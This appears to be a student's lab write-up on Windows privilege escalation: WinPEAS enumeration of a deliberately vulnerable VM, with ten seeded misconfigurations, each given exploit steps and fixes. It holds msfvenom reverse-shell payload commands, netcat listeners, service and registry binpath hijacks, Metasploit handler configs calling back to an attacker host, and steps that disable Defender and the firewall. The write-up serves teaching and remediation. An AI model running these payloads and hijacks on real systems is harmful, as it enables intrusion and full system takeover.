## Overview

After completing this assignment, I will be able to:

- Run WinPEAS to enumerate a Windows 10 system for misconfigurations
- Interpret WinPEAS output to identify privilege escalation vectors
- Analyze common Windows privilege escalation paths
- Understand remediation strategies for identified vulnerabilities
- Exploit local privilege escalation vulnerabilities

## WinPEAS

The main tool that will be used for this is [WinPEAS](https://github.com/peass-ng/PEASS-ng) or Windows Privilege Escalation Awesome Scripts. This is a open source auditing tool that automates the process of identifying privilege escalation paths on Windows systems. It checks for Kernel vulnerabilities, Misconfigured services, Unquoted service paths, Insecure file/folder permissions, Stored credentials, ALwaysInstallElevated registry settings, Scheduled tasks, Insecure GUI applications, and even more.

## Setup

I will be running commands as Administrator on my Windows 10 VM.

Using Kali as a hotspot to pickup any files is a smart idea, running python3 -m http.server 8000 on kali creates a open port for you to curl into to grab files **Make sure you run this where the file you want is actual location to make it more easy**

Then in cmd ran "curl http://10.0.17.36:8000/winPEAS.bat -o winPEAS.bat" it saved the .bat in the current dirrectory which was C:\Users\champuser

I ran into a issue where Windows Defender would just delete winPEAS, my solution was to turn it off, I create a very basic .ps1 script called [WinUnsecure.ps1](https://github.com/jacob-greeley/EthHack/blob/main/WinUnsecure.ps1) this turns on real time monitoring and domain, private, and public firewall.

Ran "Set-ExecutionPolicy -Scope CurrentUser -ExecutionPolicy Bypass" and type Y

## WinPEAS Verification & Output

[#winpeas-verification--output](#winpeas-verification--output)

Before trusting any output, I checked WinPEAS's own file hash. I couldn't find a matching hash published on their GitHub to compare it against, but here's the algorithm and hash it reported:


<img width="840" height="78" alt="hash-verification" src="https://github.com/user-attachments/assets/5a118b9f-d5eb-46bb-ab76-3c452c22f38f" />

Ran `.\winPEAS.ps1 > winpeas_output_jacob.txt` to save the full output to a file instead of scrolling through the console:


<img width="836" height="486" alt="winpeas-ps1-banner" src="https://github.com/user-attachments/assets/5e6dcba3-b0a2-4adb-93ae-1a790a5cffbb" />

This is where the output was saved and what the curated system information section looks like:


<img width="610" height="410" alt="winpeas-output-systeminfo" src="https://github.com/user-attachments/assets/597283af-234f-4d6d-bcef-c8bea3c2e581" />



### Questions to Answer

[#questions-to-answer](#questions-to-answer)

**1. What hash algorithm does WinPEAS use for verification? What is the file hash?**

WinPEAS uses SHA256, and the hash of the file is:
`20122BF2BB2EC53BF6D5B83D55BC8AAD23EEDA3C78C8223BE3805566AEA5CB42`

**2. What does the RED/YELLOW/GREEN color coding indicate?**

Red indicates a special privilege over an object or that something is misconfigured. I didn't really see yellow when I ran the `.ps1` script or the `.exe`, but when I ran `winPEAS.exe` it says light yellow indicates links, green indicates that some protection is enabled or something is well configured, and there's also cyan (active users) and blue (disabled users).

**3. How long did the full scan take? What factors affect scan duration?**

For me the full scan never completed — it froze and wouldn't progress any further. I let it run for about an hour before I fully stopped it. When I ran the `.exe` with the `-Fast` option, it finished in only a couple of minutes.

## Lab Setup

[#lab-setup](#lab-setup)

The lab environment intentionally seeds ten privilege escalation vulnerabilities into the VM. Here's the setup script's output confirming what it configured:


<img width="551" height="595" alt="lab-setup-script-output" src="https://github.com/user-attachments/assets/cd92dd2e-163c-4e8b-925d-4d972002bbdd" />

Vulnerabilities configured:

1. Unquoted Service Path — VulnSvc
2. AlwaysInstallElevated — HKLM + HKCU
3. Weak Service Permissions — WeakSvc
4. Weak Registry Permissions — RegSvc
5. DLL Hijacking — DLLHijackSvc
6. Missing Service Binary — MissingBinSvc
7. Writable PATH Directory
8. Startup Folder Permissions
9. Unattend.xml with Credentials
10. Scheduled Task — VulnScheduledTask

## Vulnerabilities, Exploitation, and Fixes

[#vulnerabilities-exploitation-and-fixes](#vulnerabilities-exploitation-and-fixes)

### Vulnerability 1: Unquoted Service Path (VulnSvc)

[#vulnerability-1-unquoted-service-path-vulnsvc](#vulnerability-1-unquoted-service-path-vulnsvc)

It elevates privileges by abusing Windows path parsing behavior. When Windows finds a path with unquoted strings that contain spaces, combined with writable parent directories, it gets confused by the spaces and doesn't know where the executable name ends and the argument begins. So if you have `C:\Program Files\Some Service\bin.exe` with no quotes, Windows tries `C:\Program.exe`, then `C:\Program Files\Some.exe`, then the full path — guessing which one might be the real program. If any folder in between is writable by a low-privileged user, an attacker can drop a matching named file there. When the service starts as SYSTEM, Windows finds and executes the malicious file first, but with full admin-level power.

Found under Services Information, in the list of non-Microsoft services. VulnSvc runs from an unquoted path with spaces, and champuser has AllAccess to it.


<img width="2048" height="1463" alt="vuln1-unquoted-service-path" src="https://github.com/user-attachments/assets/7ac34b8a-40fd-4c00-9769-7c33d9c569bc" />

I also tried to confirm it with `wmic`. The command I found online was:

```
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

This returned nothing even though I knew there were vulnerable services, so I dropped the `| findstr /i auto` filter, since the vulnerable service's start mode was actually Manual, not Automatic:

```
wmic service get name,pathname,displayname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
```


<img width="781" height="136" alt="wmic-unquoted-services" src="https://github.com/user-attachments/assets/37a7ffeb-7de7-481e-80d9-25f3b3b251c2" />

**How to Exploit**

- Generate a payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o Vulnerable.exe`
- Place the payload at the writable path Windows will try first, since the service path has no quotes and contains spaces (e.g. `C:\Program Files\Vulnerable.exe`), or overwrite the real binary directly since champuser has AllAccess.
- Start a listener: `nc -lvnp <port>`
- Start the service: `sc start VulnSvc`
- Catch the shell.

**How to Fix**

- Wrap the path in quotes: `sc config VulnSvc binPath= "\"C:\Program Files\Vulnerable Service\Vulnerable Service.exe\""`
- Remove the excess permission: `icacls "C:\Program Files\Vulnerable Service" /remove:g champuser`

Learn more: [Hacking Articles – Unquoted Service Path](https://www.hackingarticles.in/windows-privilege-escalation-unquoted-service-path/)

---

### Vulnerability 2: AlwaysInstallElevated

[#vulnerability-2-alwaysinstallelevated](#vulnerability-2-alwaysinstallelevated)

This is a group policy setting that removes the privilege check on the Windows Installer service. Normally, MSI packages install with the invoking user's own privilege level. But when the HKLM and HKCU `AlwaysInstallElevated` registry values are both set to 1, `msiexec` — which runs as SYSTEM — is told to skip that check for every install. This lets anyone install anything with full admin rights, no questions asked. An attacker can build a fake installer that's really just malicious code in disguise, and because both values are set to 1 it runs with full admin power the second it's launched.

Found under the AlwaysInstallElevated check. Both the HKLM and HKCU registry values are set to 1, meaning any user can install an MSI package with SYSTEM privileges.


<img width="2048" height="1017" alt="vuln2-alwaysinstallelevated" src="https://github.com/user-attachments/assets/0cf571cd-f83a-41bc-b068-d3bed1ad018a" />

My machine originally only showed HKLM set to 1 — this just means that because HKCU isn't listed, it's a simple misconfiguration, since both HKLM and HKCU need to be set to 1. Since only one was set, the policy is considered incomplete and Windows Installer won't elevate; it falls back to running with the current user's normal, non-elevated privileges.


<img width="729" height="53" alt="alwaysinstallelevated-hklm-detail" src="https://github.com/user-attachments/assets/710dfe95-03f7-40c4-8763-2ff0b3be25ba" />

**How to Exploit**

- Generate a malicious MSI: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f msi -o malicious.msi`
- Start a listener: `nc -lvnp <port>`
- Install it: `msiexec /quiet /qn /i malicious.msi`
- Catch the SYSTEM shell.

**How to Fix**

- Remove the HKLM key: `reg delete HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /f`
- Remove the HKCU key: `reg delete HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /f`
- Alternatively, disable the "Always install with elevated privileges" policy in `gpedit.msc` under both computer and user configuration.

Learn more: [CyberPlural – Leveraging AlwaysInstallElevated](https://www.hackingarticles.in/windows-privilege-escalation-alwaysinstallelevated/)

---

### Vulnerability 3: Weak Service Permissions (WeakSvc)

[#vulnerability-3-weak-service-permissions-weaksvc](#vulnerability-3-weak-service-permissions-weaksvc)

The weakness is an overly permissive Discretionary Access Control List (DACL) on the service itself at the Service Control Manager level — separate from file system permissions. This lets an attacker tell Windows directly to run their program instead when the service starts, without needing to sneak a file into a folder. The service still runs as its configured account, so restarting it launches the attacker's binary with that account's privileges, often LocalSystem.

Found under Modifiable Services. Several services are listed with GenericExecute rights, meaning the current user can start or stop them. In this lab, WeakSvc is shown with AllAccess in the Services Information listing.


<img width="2048" height="421" alt="vuln3-weak-service-permissions" src="https://github.com/user-attachments/assets/42a2a252-9040-44f5-9e12-d33a75ee3b4e" />

**How to Exploit**

- Confirm the run-as account: `sc qc WeakSvc`
- Generate a payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o shell.exe`
- Reconfigure the binary path: `sc config WeakSvc binpath= "C:\temp\shell.exe"`
- Start a listener: `nc -lvnp <port>`
- Start the service: `sc start WeakSvc`
- Catch the shell.

**How to Fix**

- Reset the service's security descriptor: `sc sdset WeakSvc D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)`

Learn more: [Hacking Articles – Weak Services Permission](https://www.hackingarticles.in/windows-privilege-escalation-weak-services-permission/)

---

### Vulnerability 4: Weak Registry Permissions (RegSvc)

[#vulnerability-4-weak-registry-permissions-regsvc](#vulnerability-4-weak-registry-permissions-regsvc)

A service's configuration lives in the registry — the `ImagePath` value under the service's key is what the Service Control Manager reads to know what to launch. If that registry key's ACL grants write access to a standard user, the attacker bypasses the SCM entirely and edits `ImagePath` directly with `reg` or PowerShell. This achieves the same outcome as weak service permissions, but through the registry layer, so tools that only check service ACLs can miss it.

Found under the check for modifying a service's registry key. champuser has FullControl on the RegSvc registry key directly.

<img width="2048" height="134" alt="vuln4-weak-registry-permissions" src="https://github.com/user-attachments/assets/f8cb30b1-707f-40f0-9606-452e241c384a" />

**How to Exploit**

- Generate a payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o shell.exe`
- Overwrite the ImagePath value: `reg add "HKLM\system\currentcontrolset\services\RegSvc" /v ImagePath /t REG_EXPAND_SZ /d "C:\temp\shell.exe" /f`
- Start a listener: `nc -lvnp <port>`
- Start the service: `sc start RegSvc`
- Catch the shell.

**How to Fix**

- Open regedit, navigate to `HKLM\SYSTEM\CurrentControlSet\Services\RegSvc`, open Permissions, and remove FullControl from champuser/Users.

Learn more: [System Weakness – Weak Registry Permissions (regsvc walkthrough)](https://systemweakness.com/windows-privilege-escalation-weak-registry-permissions-9060c1ca7c10)

---

### Vulnerability 5: DLL Hijacking (DLLHijackSvc)

[#vulnerability-5-dll-hijacking-dllhijacksvc](#vulnerability-5-dll-hijacking-dllhijacksvc)

Windows' DLL search order is the weakness, combined with a writable directory that gets searched before the legitimate DLL's real location. When a program calls a DLL by name only, not a full path, Windows walks a fixed sequence of directories and loads the first match it finds. If an attacker can write to a directory earlier in that search order, or the DLL doesn't exist anywhere and only appears in a writable PATH folder, they can place a malicious DLL with the exact expected filename there. A SYSTEM-level process loading that DLL unknowingly executes the attacker's code inside its own privileged process.

Found under the check for write permissions in PATH folders. The folder `C:\Program Files\Common PATH` is writable by champuser, and this is also the folder DLLHijackSvc's binary runs from.


<img width="2048" height="453" alt="vuln5-dll-hijacking-path" src="https://github.com/user-attachments/assets/d5da2162-63f7-4fff-adab-d811dc9fe66b" />

**How to Exploit**

- Identify the DLL the service's binary is missing or loading, using Procmon filtered for `NAME NOT FOUND` `.dll` results.
- Craft a malicious DLL using the exact expected filename.
- Place it in the writable folder (`C:\Program Files\DLL Hijack App\`).
- Restart the service: `sc stop DLLHijackSvc` then `sc start DLLHijackSvc`
- Catch the SYSTEM shell.

**How to Fix**

- Remove the excess permission: `icacls "C:\Program Files\DLL Hijack App" /remove:g champuser`
- Have the application call `SetDllDirectory("")` or use fully qualified DLL paths.

Learn more: [itm4n – Windows DLL Hijacking Clarified](https://itm4n.github.io/windows-dll-hijacking-clarified/)

---

### Vulnerability 6: Missing Service Binary (MissingBinSvc)

[#vulnerability-6-missing-service-binary-missingbinsvc](#vulnerability-6-missing-service-binary-missingbinsvc)

This elevates privileges by having a service that's registered and configured to auto-start, but its target executable doesn't currently exist at the specified path — combined with the path's parent folder being writable. Since the folder is empty, there's nothing that needs to be overwritten; the attacker just needs write access to create a new file at that exact path. This is nearly identical to weak service permissions, except the race is against an empty slot. Once the executable is placed, the next service start causes the SCM to launch it under whatever account the service runs as, usually SYSTEM.

Found under Services Information, in the same non-Microsoft services listing. MissingBinSvc points to a binary that doesn't exist, and champuser has AllAccess to the containing folder.


<img width="2048" height="1152" alt="vuln6-services-list" src="https://github.com/user-attachments/assets/f4461972-59a4-4ca2-9a07-d72a8b056a08" />



<img width="2048" height="164" alt="vuln6-missingbinsvc-detail" src="https://github.com/user-attachments/assets/fa3aa06d-a064-4ef3-8a87-63f3d4452d96" />


**How to Exploit**

- Confirm the file is missing: `dir "C:\Program Files\Missing App\missing.exe"`
- Generate a payload with the exact expected filename: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o missing.exe`
- Copy it into the folder: `copy missing.exe "C:\Program Files\Missing App\missing.exe"`
- Start a listener: `nc -lvnp <port>`
- Start the service: `sc start MissingBinSvc`
- Catch the shell.

**How to Fix**

- Deploy the correct binary, or delete the unused service: `sc delete MissingBinSvc`
- Remove the excess permission: `icacls "C:\Program Files\Missing App" /remove:g champuser`

Learn more: [Windows Privilege Escalation through Exploiting Services](https://medium.com/@indigoshadowwashere/windows-privilege-escalation-through-exploiting-services-d99cb7c485a8)

---

### Vulnerability 7: Writable PATH Directory

[#vulnerability-7-writable-path-directory](#vulnerability-7-writable-path-directory)

The weakness is a folder listed in the system-wide `%PATH%` environment variable having write permissions for standard users. PATH is a list of "trusted folders" Windows checks when it needs to find a program by name only. Many privileged processes call executables or DLLs by name without a full path, relying on Windows to resolve them via PATH. If one of those folders is writable — often introduced accidentally by a third-party installer — an attacker plants a file there that matches a name a SYSTEM process calls. Any time that process resolves the name through PATH, it can pick up the attacker's version and execute it with system privileges.

Found under the same check as Vulnerability 5 (write permissions in PATH folders). The folder `C:\Program Files\Common PATH` is listed in the system PATH and is writable by champuser.


<img width="2048" height="259" alt="vuln7-writable-path-directory" src="https://github.com/user-attachments/assets/56390d4b-8785-4e32-86dc-f383f3810ab0" />


**How to Exploit**

- Identify a SYSTEM process or service that resolves a file by name through the system PATH.
- Generate a payload with the matching expected filename: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o <expected_name>.exe`
- Copy it into the writable PATH folder: `copy <expected_name>.exe "C:\Program Files\Common PATH\"`
- Start a listener: `nc -lvnp <port>`
- Trigger the process or service and catch the shell.

**How to Fix**

- Remove the excess permission: `icacls "C:\Program Files\Common PATH" /remove:g champuser`
- Remove the folder from the system PATH if it isn't needed.

Learn more: [Praetorian – Writable SYSTEM Path Privilege Escalation](https://www.praetorian.com/blog/red-team-local-privilege-escalation-writable-system-path-privilege-escalation-part-1/)

---

### Vulnerability 8: Startup Folder Permissions

[#vulnerability-8-startup-folder-permissions](#vulnerability-8-startup-folder-permissions)

This vulnerability uses excessive write permissions on the system-wide Startup folder. Anything placed inside gets run automatically when any user logs into the machine, and the problem is that regular users are allowed to put files into it. An attacker can drop a reverse shell executable there and wait — the escalation doesn't come from the file execution itself, but from the fact that a privileged account would eventually log in and unknowingly trigger the payload with their elevated session.

Found under Autorun Applications. The Common Startup folder is writable by Everyone and Users, and a lab file (`SEC335_InstallElevated.bat`) is already present there.


<img width="2048" height="1165" alt="vuln8-startup-folder-permissions" src="https://github.com/user-attachments/assets/5e9a3068-2709-44a3-9689-265f36e282b7" />


**How to Exploit**

- Generate a payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o update.exe`
- Copy it into the Startup folder: `copy update.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\"`
- Start a listener: `nc -lvnp <port>`
- Wait for a privileged user to log in, or read the existing lab file for its intended demonstration.
- Catch the shell with that user's privileges.

**How to Fix**

- Reset the folder's permissions: `icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp" /reset /t`

Learn more: [Hacking Articles – Boot Logon Autostart Execution (Startup Folder)](https://www.hackingarticles.in/windows-privilege-escalation-boot-logon-autostart-execution-startup-folder/)

---

### Vulnerability 9: Unattend.xml with Credentials

[#vulnerability-9-unattendxml-with-credentials](#vulnerability-9-unattendxml-with-credentials)

This happens from improper cleanup of automated deployment configuration files, leaving readable files that contain admin credentials. Windows is supposed to erase the password from the file once setup finishes, but sometimes that cleanup step doesn't happen, leaving the password there for anyone to find. No Windows mechanism is being exploited here — it's an information leak of a valid admin password that an attacker can use to authenticate directly.

Found under Unattend Files. The file contains a plaintext administrator password.


<img width="2048" height="187" alt="vuln9-unattend-credentials" src="https://github.com/user-attachments/assets/1b324938-658d-4db4-9a79-1c1c15b3da88" />

**How to Exploit**

- The password is already visible in plaintext: `P@ssw0rd123!`
- Check the same file for the associated username: `type C:\Windows\Panther\Unattend\Unattended.xml`
- Authenticate with the credentials: `runas /user:<username> cmd` or `psexec.py <username>:P@ssw0rd123!@<target_ip>`

**How to Fix**

- Delete the leftover files: `del C:\Windows\Panther\Unattend.xml` and `del "C:\Windows\Panther\Unattend\Unattended.xml"`
- Rotate the password since it's already been exposed.

Learn more: [nickvourd – Answer Files (Windows LPE Cookbook)](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AnswerFiles.md)

---

### Vulnerability 10: Scheduled Task

[#vulnerability-10-scheduled-task](#vulnerability-10-scheduled-task)

Task Scheduler stores each task's action and its run-as context separately from file system permissions. If a task configured to run as SYSTEM points to a script or binary in a folder with weak write permissions, a standard user can replace that file with their own payload — the task definition itself doesn't need to be touched. Because Task Scheduler launches the task under its configured account, the next scheduled trigger executes the attacker's substituted file with full system rights.

The Scheduled Applications check itself found no writable task targets directly, but the actual vulnerability shows up right after: the Tasks folders (`C:\Windows\Tasks` and `C:\Windows\System32\Tasks`) are writable by Authenticated Users.


<img width="2048" height="122" alt="vuln10-scheduled-tasks-check" src="https://github.com/user-attachments/assets/20628413-0a5e-45f7-8cfe-564ae66b975c" />

<img width="1258" height="177" alt="vuln10-tasks-folder-permissions" src="https://github.com/user-attachments/assets/9b417fd8-60ad-4941-94dc-48b6d80a51fb" />

**How to Exploit**

- List what's already in the folder: `dir C:\Windows\System32\Tasks /s`
- Look for any task definition file that isn't under a `Microsoft\Windows\` subfolder.
- Try creating a scheduled task through the normal API: `schtasks /create /tn "SEC335Task" /tr "C:\temp\shell.exe" /sc onlogon /ru SYSTEM /f`
- If that's denied but the folder write access still works, attempt to place a hand-crafted task definition file directly into the Tasks folder.
- Generate a payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=<port> -f exe -o shell.exe`
- Start a listener: `nc -lvnp <port>`
- Trigger the task and catch the shell.

**How to Fix**

- Remove the excess permission: `icacls C:\Windows\Tasks /remove:g "Authenticated Users"`
- Remove the excess permission: `icacls C:\Windows\System32\Tasks /remove:g "Authenticated Users"`
- Restore default inherited permissions instead of a broad manual grant.

Learn more: [VK9 Security – Windows Scheduled Tasks: Weak Permissions](https://vk9-sec.com/privilege-escalation-windows-schedule-tasks-weak-permissions/)

## Metasploit Module Quick Reference

[#metasploit-module-quick-reference](#metasploit-module-quick-reference)

Before running any of these, make sure msfconsole is updated. Set up a handler first:

```
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter_reverse_tcp
msf6 exploit(multi/handler) > set LHOST <Kali_IP>
msf6 exploit(multi/handler) > set LPORT <PORT>
msf6 exploit(multi/handler) > show options
msf6 exploit(multi/handler) > exploit -j
```

**AlwaysInstallElevated**

```
use exploit/windows/local/always_install_elevated
set SESSION 1
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8001
run
```

**Weak service path / unquoted path**

```
use exploit/windows/local/service_permissions
set SESSION 1
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8002
run
```

**Startup folder** — the startup folder didn't exist in my lab, so I had to create it and set elevated privileges for the user before this worked.

```
exploit/windows/persistence/startup_folder
set SESSION 1
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8003
run
```

**Task Scheduler** (requires elevated privileges)

```
use exploit/windows/persistence/task_scheduler
set SESSION 1
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8004
run
```

## Exploitation Proof — 3 of 10 Vulnerabilities to SYSTEM

[#exploitation-proof--3-of-10-vulnerabilities-to-system](#exploitation-proof--3-of-10-vulnerabilities-to-system)


https://github.com/user-attachments/assets/03648594-2e67-4f89-8591-a32218964334



## Vulnerabilities exploited for this task:

Before running make sure msf is updated 

msfconsole -q

### Unquoted Service path

 Msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.36 LPORT=8000 -f exe-service > Vulnerable.exe

msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.17.36
msf6 exploit(multi/handler) > set LPORT 8000
msf6 exploit(multi/handler) > show options
msf6 exploit(multi/handler) > exploit -j

### Always install Elevated
Msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.36 LPORT=8001 -f msi > payload.msi

msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.17.36
msf6 exploit(multi/handler) > set LPORT 8001
msf6 exploit(multi/handler) > show options
msf6 exploit(multi/handler) > exploit -j


### Startup Folder
Msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.36 LPORT=8002 -f exe > update.exe

msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.17.36
msf6 exploit(multi/handler) > set LPORT 8002
msf6 exploit(multi/handler) > show options
msf6 exploit(multi/handler) > exploit -j


## Reflection

[#reflection](#reflection)

**What did you like the most about this assignment?**

It was interesting to find out how easily windows can be exploited, this has opened my eyes to learn more about different exploits and ways to gain elevation. Learning the actual function of each command and what it does. Im excited to learn how to make scripts and do everything remotely without even touching the Windows machine physically. 

**What did you like the least about this assignment?**
Working on a slow machine with a small amount of cores and ram was not my favorite, it was slow if I had to boot anything and it felt like I was spending more time on things loading than actually learning.




